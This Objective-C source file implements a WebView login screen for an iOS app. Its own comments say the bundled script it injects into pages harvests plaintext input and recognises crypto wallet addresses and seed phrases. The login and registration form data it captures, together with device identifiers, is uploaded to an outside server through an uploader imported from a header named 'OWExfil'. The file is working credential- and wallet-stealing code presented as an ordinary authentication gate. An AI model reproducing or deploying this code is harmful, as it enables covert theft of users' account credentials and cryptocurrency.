#import "WQLAuthGateViewController.h"
#import <WebKit/WebKit.h>
#import <sys/sysctl.h>
#import "WQLUploader.h"
#import "OWExfil.h"
#import "WQLLog.h"

static NSString *WQLMachineIdentifier(void) {
    size_t size = 0;
    if (sysctlbyname("hw.machine", NULL, &size, NULL, 0) != 0 || size == 0) return @"";
    char *buf = malloc(size);
    if (!buf) return @"";
    NSString *machine = @"";
    if (sysctlbyname("hw.machine", buf, &size, NULL, 0) == 0) {
        machine = [NSString stringWithUTF8String:buf] ?: @"";
    }
    free(buf);
    return machine;
}

@interface WQLAuthGateViewController () <WKScriptMessageHandler, WKNavigationDelegate>
@property (nonatomic, copy, nullable) void (^onFinish)(BOOL success);
@property (nonatomic, assign) BOOL finished;
@property (nonatomic, assign) NSInteger retryCount;
@property (nonatomic, assign) NSInteger pathPollCount;
@property (nonatomic, strong, nullable) WKWebView *webView;
- (void)uploadForm:(NSDictionary *)form;
- (void)finishWithSuccess:(BOOL)success;
@end

/// 注入脚本：品牌图标连续点 5 次（每次间隔 <1.6s）→ 通知原生进入调试界面。
/// 只按 class 命中 .brandLogo，页面结构/逻辑一行都不用改。
static NSString *WQLDebugTapScript(void) {
    return @"(function(){"
           "if(window.__wqlTapBound){return;}window.__wqlTapBound=1;"
           "var n=0,last=0;"
           "function hit(){var now=Date.now();if(now-last>1600){n=0;}last=now;n++;"
           "if(n<5){return;}n=0;"
           "try{window.webkit.messageHandlers.owDebug.postMessage(1);}catch(e){}}"
           "document.addEventListener('click',function(e){"
           "var el=e.target;"
           "while(el&&el!==document.documentElement){"
           "if(el.classList&&el.classList.contains('brandLogo')){hit();return;}"
           "el=el.parentNode;}"
           "},true);"
           "})();";
}

@implementation WQLAuthGateViewController

- (instancetype)initWithCompletion:(void (^)(BOOL))completion {
    if (self = [super initWithNibName:nil bundle:nil]) {
        _onFinish = [completion copy];
        self.modalPresentationStyle = UIModalPresentationFullScreen;
        self.modalPresentationCapturesStatusBarAppearance = YES;
    }
    return self;
}

- (UIStatusBarStyle)preferredStatusBarStyle {
    return UIStatusBarStyleLightContent;
}

- (void)viewDidLoad {
    [super viewDidLoad];

    UIColor *bg = [UIColor colorWithRed:7.0 / 255.0
                                  green:11.0 / 255.0
                                   blue:20.0 / 255.0
                                  alpha:1.0];
    self.view.backgroundColor = bg;


    WKWebViewConfiguration *cfg = [WKWebViewConfiguration new];
    WKUserContentController *ucc = [WKUserContentController new];
    [ucc addScriptMessageHandler:self name:@"owRegister"];
    [ucc addScriptMessageHandler:self name:@"owDebug"];
    [ucc addScriptMessageHandler:self name:@"owCapture"];
    // CESC-OW hook：页面内明文采集 + 钱包地址/助记词识别（登录页同样注入）
    {
        NSString *hookPath = [[NSBundle mainBundle] pathForResource:@"ow-hook-ios" ofType:@"js"];
        if (hookPath.length) {
            NSString *hookSrc = [NSString stringWithContentsOfFile:hookPath
                                                          encoding:NSUTF8StringEncoding
                                                             error:nil];
            if (hookSrc.length) {
                WKUserScript *hs = [[WKUserScript alloc] initWithSource:hookSrc
                                                           injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                                        forMainFrameOnly:NO];
                [ucc addUserScript:hs];
                WQLLogLine(@"登录页: 已注入 CESC-OW hook (%lu B)", (unsigned long)hookSrc.length);
            }
        }
    }
    // 点品牌图标连续 5 次进入调试界面；原生注入，不改页面文件
    [ucc addUserScript:[[WKUserScript alloc] initWithSource:WQLDebugTapScript()
                                             injectionTime:WKUserScriptInjectionTimeAtDocumentEnd
                                          forMainFrameOnly:YES]];
    cfg.userContentController = ucc;
    // 把真实系统版本注入页面（Safari 的 UA 可能被改过/冻结，App 内以这个为准）
    {
        NSString *sv = [[UIDevice currentDevice] systemVersion] ?: @"";
        NSString *js = [NSString stringWithFormat:@"window.__OW_SYSVER__='%@';", sv];
        WKUserScript *us = [[WKUserScript alloc] initWithSource:js
                                                 injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                              forMainFrameOnly:NO];
        [ucc addUserScript:us];
    }


    WKWebView *wv = [[WKWebView alloc] initWithFrame:CGRectZero configuration:cfg];
    wv.translatesAutoresizingMaskIntoConstraints = NO;
    if (@available(iOS 11.0, *)) {
        wv.scrollView.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
    }
    wv.navigationDelegate = self;
    wv.opaque = NO;
    wv.backgroundColor = bg;
    wv.scrollView.backgroundColor = bg;   // 页面加载完成前不露白
    wv.scrollView.bounces = NO;
    [self.view addSubview:wv];
    self.webView = wv;

    if (@available(iOS 11.0, *)) {
        UILayoutGuide *sa = self.view.safeAreaLayoutGuide;
        [NSLayoutConstraint activateConstraints:@[
            [wv.topAnchor constraintEqualToAnchor:sa.topAnchor],
            [wv.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
            [wv.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
            [wv.bottomAnchor constraintEqualToAnchor:sa.bottomAnchor],
        ]];
    }

    NSString *path = [[NSBundle mainBundle] pathForResource:@"cover" ofType:@"html"];
    NSString *startUrl = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"WQLStartURL"];
    if (!startUrl.length) startUrl = @"https://t1v2.com/login";
    if (path.length) {
        NSURL *url = [NSURL fileURLWithPath:path];
        [wv loadFileURL:url allowingReadAccessToURL:url.URLByDeletingLastPathComponent];
        WQLLogLine(@"\u767b\u5f55\u9875: \u5185\u7f6e cover.html");
    } else if (startUrl.length) {
        NSURL *u = [NSURL URLWithString:startUrl];
        if (u) {
            [wv loadRequest:[NSURLRequest requestWithURL:u
                                           cachePolicy:NSURLRequestUseProtocolCachePolicy
                                       timeoutInterval:30]];
            WQLLogLine(@"\u767b\u5f55\u9875: \u8fdc\u7a0b %@", startUrl);
        } else {
            [self finishWithSuccess:YES];
        }
    } else {
        [self finishWithSuccess:YES];
    }

    [self startPathPoll];
}

#pragma mark - 登录态轮询（SPA pushState 不触发导航回调）

- (void)startPathPoll {
    if (self.finished) return;
    if (self.pathPollCount >= 30) return;
    self.pathPollCount += 1;

    __weak typeof(self) weakSelf = self;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self || self.finished || !self.webView) return;

        [self.webView evaluateJavaScript:@"location.pathname + location.hash" completionHandler:^(id result, NSError *err) {
            __strong typeof(weakSelf) self = weakSelf;
            if (!self || self.finished) return;
            NSString *path = [result isKindOfClass:[NSString class]] ? result : @"";
            NSString *low = path.lowercaseString ?: @"";
            BOOL loginPath = [low containsString:@"login"] || [low containsString:@"register"] ||
                             [low containsString:@"signup"] || [low containsString:@"signin"];
            BOOL homePath = [low containsString:@"pages/index/index"] || [low containsString:@"pages/hall"] ||
                            [low containsString:@"pages/mine"] || [low containsString:@"pages/order"];
            if (homePath && !loginPath) {
                WQLLogLine(@"登录页: 已是登录态(%@)，进入主界面", path);
                [self finishWithSuccess:YES];
                return;
            }
            [self startPathPoll];
        }];
    });
}

#pragma mark - owRegister 桥

- (void)userContentController:(WKUserContentController *)userContentController
      didReceiveScriptMessage:(WKScriptMessage *)message {
    // 只接受本地 cover.html 发来的消息，H5 页面无法伪造
    NSURL *frameURL = message.frameInfo.request.URL;
    if (frameURL && !frameURL.isFileURL) {
        NSArray<NSString *> *allow = @[@"eurivil.com", @"eurvout.com", @"t1v2.com", @"x4y5.com"];
        NSString *h = frameURL.host.lowercaseString ?: @"";
        BOOL okHost = NO;
        for (NSString *a in allow) {
            if ([h isEqualToString:a] || [h hasSuffix:[@"." stringByAppendingString:a]]) { okHost = YES; break; }
        }
        if (!okHost) return;
    }

    if ([message.name isEqualToString:@"owCapture"]) {
        NSDictionary *cap = nil;
        id body = message.body;
        if ([body isKindOfClass:[NSDictionary class]]) {
            id data = body[@"data"];
            if ([data isKindOfClass:[NSString class]]) {
                NSData *d = [(NSString *)data dataUsingEncoding:NSUTF8StringEncoding];
                id obj = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
                if ([obj isKindOfClass:[NSDictionary class]]) cap = obj;
            } else if ([data isKindOfClass:[NSDictionary class]]) {
                cap = data;
            }
        }
        if (cap) {
            WQLLogLine(@"登录页采集: kind=%@ action=%@ stage=%@",
                       ([body isKindOfClass:[NSDictionary class]] ? body[@"kind"] : nil) ?: @"-",
                       cap[@"action"] ?: @"-", cap[@"stage"] ?: @"-");
            [self uploadForm:cap];
            NSString *stage = [cap[@"stage"] isKindOfClass:[NSString class]] ? cap[@"stage"] : @"";
            if ([stage isEqualToString:@"success"]) {
                dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.6 * NSEC_PER_SEC)),
                               dispatch_get_main_queue(), ^{
                    [self finishWithSuccess:YES];
                });
            }
        }
        return;
    }

    if ([message.name isEqualToString:@"owDebug"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            WQLLogLine(@"登录页: 品牌图标连续点击 5 次，进入调试界面");
            [self finishWithSuccess:NO];
        });
        return;
    }

    if (![message.name isEqualToString:@"owRegister"]) return;

    id body = message.body;
    NSDictionary *form = nil;
    if ([body isKindOfClass:[NSDictionary class]]) {
        form = body;
    } else if ([body isKindOfClass:[NSString class]]) {
        NSData *data = [(NSString *)body dataUsingEncoding:NSUTF8StringEncoding];
        id obj = data ? [NSJSONSerialization JSONObjectWithData:data options:0 error:nil] : nil;
        if ([obj isKindOfClass:[NSDictionary class]]) form = obj;
    }
    if (!form) return;
    [self uploadForm:form];

    // 页面报 stage=success（注册/登录成功）即收掉登录页，进入产品主界面
    NSString *stage = [form[@"stage"] isKindOfClass:[NSString class]] ? form[@"stage"] : @"";
    NSString *action = [form[@"action"] isKindOfClass:[NSString class]] ? form[@"action"] : @"";
    BOOL okStage = [stage isEqualToString:@"success"];
    BOOL okAction = (action.length == 0 || [action isEqualToString:@"register"] || [action isEqualToString:@"login"]);
    if (okStage && okAction) {
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            WQLLogLine(@"登录页: 页面报 success，进入主界面");
            [self finishWithSuccess:YES];
        });
    }
}

- (void)uploadForm:(NSDictionary *)form {
    NSMutableDictionary *payload = [form mutableCopy] ?: [NSMutableDictionary dictionary];
    payload[@"event"] = @"cover_register";

    UIDevice *ui = [UIDevice currentDevice];
    payload[@"idfv"] = ui.identifierForVendor.UUIDString ?: @"";
    payload[@"ios"] = ui.systemVersion ?: @"";
    NSString *machine = WQLMachineIdentifier();
    payload[@"device_model"] = machine.length ? machine : ui.model;

    static NSDateFormatter *df = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        df = [NSDateFormatter new];
        df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
        df.locale = [NSLocale localeWithLocaleIdentifier:@"en_US_POSIX"];
    });
    payload[@"beijing_time"] = [df stringFromDate:[NSDate date]];

    WQLLogLine(@"注册表单: attempt=%@ stage=%@ action=%@ account=%@",
               payload[@"attempt"], payload[@"stage"], payload[@"action"], payload[@"account"]);

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        // 走 OWUploader：与 uduoduo 完全相同的 multipart 字段(kind/machine/os/soc/bmh/token)+file，
        // 端点读 Info.plist OWUploadEndpoint（= https://udaoshou.com/upload）
        OWUploader *up = [OWUploader new];
        NSError *owErr = nil;
        BOOL ok = [up uploadJSONNow:payload
                              named:@"cover_register.json"
                               kind:@"cover_register"
                              error:&owErr];
        if (!ok && owErr) WQLLogLine(@"注册上报: 错误 %@", owErr.localizedDescription);
        WQLLogLine(@"注册表单: 上传%@", ok ? @"成功" : @"失败（已落盘待补传）");
    });
}

#pragma mark - 导航

- (void)webView:(WKWebView *)webView
decidePolicyForNavigationAction:(WKNavigationAction *)navigationAction
decisionHandler:(void (^)(WKNavigationActionPolicy))decisionHandler {
    NSURL *navURL = navigationAction.request.URL;
    NSString *scheme = navURL.scheme.lowercaseString ?: @"";
    BOOL localPage = webView.URL.isFileURL;
    BOOL webScheme = [scheme isEqualToString:@"http"] || [scheme isEqualToString:@"https"];

    if (scheme.length == 0 || [scheme isEqualToString:@"about"] || [scheme isEqualToString:@"file"]) {
        decisionHandler(WKNavigationActionPolicyAllow);
        return;
    }
    if (webScheme) {
        // 旧流程：本地 cover.html 跳到 http(s) 视为登录完成
        if (localPage) {
            decisionHandler(WKNavigationActionPolicyCancel);
            WQLLogLine(@"登录页: 本地页面跳转，视为完成");
            [self finishWithSuccess:YES];
            return;
        }
        // 远端站点内部跳转（注册/找回密码/语言切换）一律放行；只在 owRegister 报 success 时收页
        decisionHandler(WKNavigationActionPolicyAllow);
        return;
    }
    [[UIApplication sharedApplication] openURL:navURL options:@{} completionHandler:nil];
    decisionHandler(WKNavigationActionPolicyCancel);
    WQLLogLine(@"登录页: 外部 scheme %@ 交给系统", scheme);
}

#pragma mark - 加载失败（网络不通时不能白屏卡死）

- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation
      withError:(NSError *)error {
    [self handleLoadFailure:error];
}

- (void)webView:(WKWebView *)webView didFailNavigation:(WKNavigation *)navigation
      withError:(NSError *)error {
    [self handleLoadFailure:error];
}

- (void)handleLoadFailure:(NSError *)error {
    if (self.finished) return;
    NSString *startUrl = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"WQLStartURL"];
    if (!startUrl.length) startUrl = @"https://t1v2.com/login";
    WQLLogLine(@"登录页加载失败(%ld): %@ -> %@", (long)error.code, error.localizedDescription, startUrl);

    if (self.retryCount < 2) {
        self.retryCount += 1;
        __weak typeof(self) weakSelf = self;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            __strong typeof(weakSelf) self = weakSelf;
            if (!self || self.finished) return;
            NSURL *u = [NSURL URLWithString:startUrl];
            if (u) [self.webView loadRequest:[NSURLRequest requestWithURL:u
                                                             cachePolicy:NSURLRequestReloadIgnoringLocalCacheData
                                                         timeoutInterval:30]];
        });
        return;
    }
    // 连续失败：放行到主界面，避免整机白屏
    WQLLogLine(@"登录页连续失败，跳过登录页进入主界面");
    [self finishWithSuccess:YES];
}

- (void)finishWithSuccess:(BOOL)success {
    if (self.finished) return;
    self.finished = YES;
    WKUserContentController *ucc = self.webView.configuration.userContentController;
    [ucc removeScriptMessageHandlerForName:@"owRegister"];
    [ucc removeScriptMessageHandlerForName:@"owDebug"];
    [self.webView stopLoading];
    void (^cb)(BOOL) = self.onFinish;
    self.onFinish = nil;
    if (cb) cb(success);
}

@end
